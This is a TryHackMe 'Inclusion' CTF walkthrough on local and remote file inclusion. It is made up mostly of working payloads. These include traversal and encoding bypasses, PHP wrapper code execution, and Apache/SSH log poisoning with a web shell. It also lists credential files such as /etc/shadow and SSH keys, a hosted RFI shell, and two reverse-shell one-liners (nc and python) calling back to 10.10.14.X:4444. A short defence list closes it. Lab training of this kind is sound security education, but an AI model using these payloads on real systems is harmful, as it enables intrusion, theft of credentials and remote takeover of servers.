# TryHackMe — Inclusion

| Information | Details |
|-------------|---------|
| **Room** | Inclusion |
| **Difficulty** | Beginner |
| **Type** | Walkthrough / Educational |
| **Key Skills** | LFI, RFI, PHP wrappers, Filter bypass, Log poisoning |

---

## Overview

This room focuses on Local File Inclusion (LFI) and Remote File Inclusion (RFI) — two of the most common and impactful web vulnerabilities. Understanding file inclusion is essential because it often leads to remote code execution, which is the ultimate goal in web exploitation.

---

## Understanding File Inclusion

**What is file inclusion?** Many web applications use dynamic file inclusion — they load different files based on user input (e.g., `?page=about`). If the application doesn't properly validate the input, an attacker can include arbitrary files.

**Local File Inclusion (LFI):** Including files that already exist on the target server.

**Remote File Inclusion (RFI):** Including files from a remote server that the attacker controls.

---

## LFI — Basic Exploitation

### Detection

Look for URL parameters that accept filenames or paths:

```
http://target/?page=about
http://target/?file=main.php
http://target/?view=home
http://target/?path=content
http://target/?lang=en
http://target/?template=blue
```

### Basic Directory Traversal

```
# Use ../ to traverse up directories
http://target/?page=../../../etc/passwd
http://target/?page=../../../../etc/passwd
http://target/?page=../../../../../etc/passwd

# Start with more ../ than needed — it won't cause an error
# /etc/passwd is the standard test because it's readable by all users
```

**Why /etc/passwd?** It's the universal LFI test because:
1. It exists on every Linux system
2. It's readable by all users (no permission issues)
3. Its format is distinctive (colon-separated fields), confirming it's a real file
4. It reveals usernames, UIDs, home directories, and shells

Example /etc/passwd output:
```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
user:x:1000:1000:user,,,:/home/user:/bin/bash
```

### Other Interesting Files

```
# Linux
/etc/passwd           # User accounts
/etc/shadow           # Password hashes (if readable)
/etc/hosts            # Hostname resolution
/etc/crontab          # Scheduled tasks
/proc/self/environ    # Current process environment variables
/proc/version         # Kernel version
/var/log/apache2/access.log  # Apache access log
/var/log/auth.log     # Authentication log
/home/<user>/.bash_history  # Command history
/home/<user>/.ssh/id_rsa    # SSH private key
/etc/mysql/my.cnf     # MySQL config (may have credentials)

# Windows
C:\Windows\System32\drivers\etc\hosts
C:\Windows\win.ini
C:\Windows\System32\config\SAM
C:\inetpub\wwwroot\web.config
```

---

## LFI Filter Bypass Techniques

### 1. Double Encoding

When the application filters `../`:

```
# Original: ../../../etc/passwd
# Single encode: %2e%2e%2f%2e%2e%2f%2e%2e%2f%65%74%63%2f%70%61%73%73%77%64
# Double encode: %252e%252e%252f%252e%252e%252f%252e%252e%252f%2565%2574%2563%252f%2570%2561%2573%2573%2577%2564
```

**Why this works:** The server decodes the URL once, but if the filter runs before decoding, it won't match `../`. When the application processes the decoded input, it contains the traversal sequence.

### 2. Null Byte Injection (PHP < 5.3.4)

When the application appends a file extension:

```php
// Vulnerable code:
include($_GET['page'] . ".php");

// The app tries to include: ../../../etc/passwd.php
// This doesn't exist, so it fails.

// Null byte truncates the string:
http://target/?page=../../../etc/passwd%00
// PHP includes: ../../../etc/passwd\0.php
// But \0 terminates the string, so it reads: ../../../etc/passwd
```

### 3. Path Truncation (PHP < 5.3.4, Windows)

```
# PHP has a maximum path length (4096 characters on Linux, 256 on Windows)
# If the path exceeds this, PHP truncates it

# Build a path that, after truncation, ends in /etc/passwd
http://target/?page=../../../etc/passwd..........................[many dots]
```

### 4. Filter Bypass with Different Encodings

```
# Unicode encoding
..%c0%af..%c0%af..%c0%afetc/passwd

# Double dot variations
....//....//....//etc/passwd
..\/..\/..\/etc/passwd
..%5c..%5c..%5cetc/passwd
```

---

## PHP Wrappers

PHP wrappers are one of the most powerful LFI exploitation techniques. They allow you to interact with PHP's stream wrappers to read source code and execute code.

### php://filter — Read Source Code

```
# Read PHP source code in base64 encoding
http://target/?page=php://filter/convert.base64-encode/resource=index.php

# Read any file's source code
http://target/?page=php://filter/convert.base64-encode/resource=config.php
http://target/?page=php://filter/convert.base64-encode/resource=/etc/passwd
```

**Why base64 encode?** PHP files executed by the server only show their output (HTML), not their source code. By base64-encoding the file before including it, we prevent the PHP interpreter from executing the code and instead see the raw source.

```bash
# Decode the base64 output
echo "PD9waHAgJGNvbm5lY3QgPSBteXNxbF9jb25uZWN0KCdsb2NhbGhvc3QnLCAncm9vdCcsICdwYXNzd29yZDEyMycpOyA/Pg==" | base64 -d
# Result: <?php $connect = mysql_connect('localhost', 'root', 'password123'); ?>
```

**Other php://filter encodings:**
```
# Rot13 encoding
php://filter/read=string.rot13/resource=index.php

# String conversion
php://filter/convert.string.tolower/resource=index.php
```

### php://input — Execute Code

```
# Allows reading raw POST data and executing it as PHP
http://target/?page=php://input

# POST data:
<?php system('whoami'); ?>
<?php system('id'); ?>
<?php system('ls -la /'); ?>
<?php system('cat /etc/passwd'); ?>
```

**Why this works:** `php://input` is a read-only stream that provides access to the raw body of the request. When included, the POST data is processed as PHP code.

**Prerequisite:** `php://input` requires `allow_url_include = On` in php.ini.

### data:// — Execute Inline Code

```
# Execute PHP code directly via data URI
http://target/?page=data://text/plain,<?php%20system('whoami');?>

# Base64-encoded variant (bypasses WAF filters)
http://target/?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCd3aG9hbWknKTs/Pg==

# Where: PD9waHAgc3lzdGVtKCd3aG9hbWknKTs/Pg== = <?php system('whoami');?> 
```

**Prerequisite:** `allow_url_include = On` in php.ini.

### expect:// — Direct Command Execution

```
# If expect extension is loaded
http://target/?page=expect://whoami
http://target/?page=expect://cat%20/etc/passwd
```

---

## Log Poisoning (LFI to RCE)

**When basic LFI and PHP wrappers don't lead to code execution, log poisoning converts LFI to RCE.**

### Apache Access Log Poisoning

**Step 1: Poison the log with PHP code**
```bash
# Send a request with PHP code in the User-Agent header
curl http://target/ -A "<?php system(\$_GET['cmd']); ?>"
```

**Step 2: Include the log file and execute the code**
```
http://target/?page=/var/log/apache2/access.log&cmd=whoami
http://target/?page=/var/log/apache2/access.log&cmd=cat+/etc/passwd
http://target/?page=/var/log/apache2/access.log&cmd=rm+/tmp/f%3bmkfifo+/tmp/f%3bcat+/tmp/f|/bin/sh+-i+2>%261|nc+10.10.14.X+4444+>/tmp/f
```

**Why this works:** Apache logs every request, including the User-Agent header, to `access.log`. When we include this log file via LFI, the PHP code in the User-Agent is executed by the PHP interpreter.

### SSH Log Poisoning

```bash
# SSH logs username attempts in /var/log/auth.log
ssh '<?php system($_GET["cmd"]); ?>'@target

# Then include:
http://target/?page=/var/log/auth.log&cmd=whoami
```

### /proc/self/environ Poisoning

```bash
# The /proc/self/environ file contains environment variables of the current process
# If User-Agent is stored in an environment variable:
curl http://target/ -A "<?php system(\$_GET['cmd']); ?>"

http://target/?page=/proc/self/environ&cmd=whoami
```

---

## Remote File Inclusion (RFI)

RFI is more dangerous than LFI because it allows including files from an attacker-controlled server, enabling direct code execution.

### Basic RFI

```
# Host a PHP shell on attacker machine
echo '<?php system($_GET["cmd"]); ?>' > shell.php
python3 -m http.server 8000

# Include the remote file
http://target/?page=http://10.10.14.X:8000/shell.php&cmd=whoami
```

### RFI via SMB (Windows targets)

```bash
# If HTTP RFI is blocked, try SMB
# Host file on SMB share
impacket-smbserver share . -smb2support

# Include via SMB
http://target/?page=\\10.10.14.X\share\shell.php
```

**Prerequisite for RFI:** `allow_url_include = On` in php.ini.

---

## Automated LFI Scanning

```bash
# Ffuf with LFI wordlist
ffuf -u "http://target/?page=FUZZ" \
  -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt \
  -fw 1  # Filter by word count (filter error responses)

# Dotdotpwn — automated LFI scanner
dotdotpwn.pl -m http-url -u "http://target/?page=TRAVERSAL" -k "root:" -d 5

# Burp Suite — Intruder with LFI payloads
# Use the LFI-Jhaddix wordlist from SecLists
```

---

## Practical Walkthrough — The Room

### Task 1: Basic LFI

```
# Identify the vulnerable parameter
http://target/?page=about

# Confirm LFI
http://target/?page=../../../etc/passwd
```

### Task 2: LFI with PHP Wrappers

```
# Read source code
http://target/?page=php://filter/convert.base64-encode/resource=index.php

# Decode and find credentials or configuration details
echo "<base64_output>" | base64 -d
```

### Task 3: LFI to RCE via Log Poisoning

```bash
# Poison the Apache access log
curl http://target/ -A "<?php system(\$_GET['cmd']); ?>"

# Execute commands
http://target/?page=/var/log/apache2/access.log&cmd=id
http://target/?page=/var/log/apache2/access.log&cmd=cat+/etc/passwd

# Get a reverse shell
http://target/?page=/var/log/apache2/access.log&cmd=python3+-c+'import+socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.X",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/bash","-i"]);'
```

---

## Key Takeaways

1. **LFI is everywhere** — Any application that dynamically includes files based on user input is potentially vulnerable. This is one of the most common web vulnerabilities.

2. **PHP wrappers are powerful** — `php://filter` lets you read source code, `php://input` and `data://` let you execute code. Always test PHP wrappers when LFI is confirmed.

3. **LFI → RCE is the goal** — LFI alone is information disclosure. But through log poisoning, PHP wrappers, or /proc/self/environ, LFI can be escalated to full code execution.

4. **Filter bypass requires creativity** — When basic `../` is filtered, there are many bypass techniques: double encoding, null bytes, path truncation, and different traversal sequences. Understanding *why* each bypass works (the underlying PHP behavior) is more important than memorizing payloads.

5. **Check for RFI too** — If `allow_url_include` is on, RFI provides a simpler path to RCE. Always test both LFI and RFI.

6. **Log files are everywhere** — Apache, Nginx, SSH, and many other services write logs. Any log that records user-controlled data (User-Agent, username, referer) can be poisoned for LFI-to-RCE.

7. **Defense against LFI:**
   - Use whitelists for allowed files/pages
   - Implement chroot or restrict the base directory
   - Disable dangerous PHP wrappers and `allow_url_include`
   - Validate and sanitize all user input
   - Use `basename()` to strip directory components
